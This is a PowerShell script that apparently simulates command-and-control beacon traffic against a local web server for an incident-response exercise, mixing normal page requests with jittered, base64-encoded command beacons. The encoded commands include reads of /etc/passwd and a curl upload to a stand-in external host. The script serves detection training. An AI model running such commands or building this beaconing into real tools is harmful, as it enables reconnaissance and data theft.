# simulate_attack_a.ps1
# Scenario A (IR-2026-0147) — Generates normal + beacon traffic

$BaseUrl = "http://127.0.0.1:8080"

$Commands = @(
    "whoami",
    "cat /etc/passwd",
    "curl http://203.0.113.88/upload",
    "whoami",
    "cat /etc/passwd",
    "ipconfig /all"
)

function Encode-Base64($text) {
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($text)
    return [Convert]::ToBase64String($bytes)
}

function Send-Request($path) {
    try {
        $response = Invoke-WebRequest -Uri "$BaseUrl$path" -UseBasicParsing -TimeoutSec 5
        $ts = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
        Write-Host "[$ts] GET $path -> $($response.StatusCode)"
    } catch {
        Write-Host "[!] Request failed: $path"
    }
}

Write-Host "=== Scenario A traffic simulation ==="
Write-Host "Target: $BaseUrl"
Write-Host "Duration: ~10 minutes (6 beacon cycles + normal noise)"
Write-Host ""

Write-Host "--- Sending normal traffic (noise) ---"
Send-Request "/"
Send-Request "/products"
Send-Request "/about"
Send-Request "/contact"
Start-Sleep -Seconds 15

Write-Host ""
Write-Host "--- Starting beacon traffic (every ~62s) ---"

for ($i = 0; $i -lt $Commands.Count; $i++) {
    $cmd = $Commands[$i]
    $encoded = Encode-Base64 $cmd
    $path = "/api/v1/status?d=$encoded"

    Send-Request $path
    Write-Host "    (decoded: $cmd)"

    $jitter = Get-Random -Minimum 60 -Maximum 65
    Write-Host "    Waiting $jitter seconds until next beacon..."
    Start-Sleep -Seconds $jitter

    if ($i % 2 -eq 0) {
        Send-Request "/"
        Start-Sleep -Seconds 3
    }
}

Write-Host ""
Write-Host "=== Simulation complete ==="
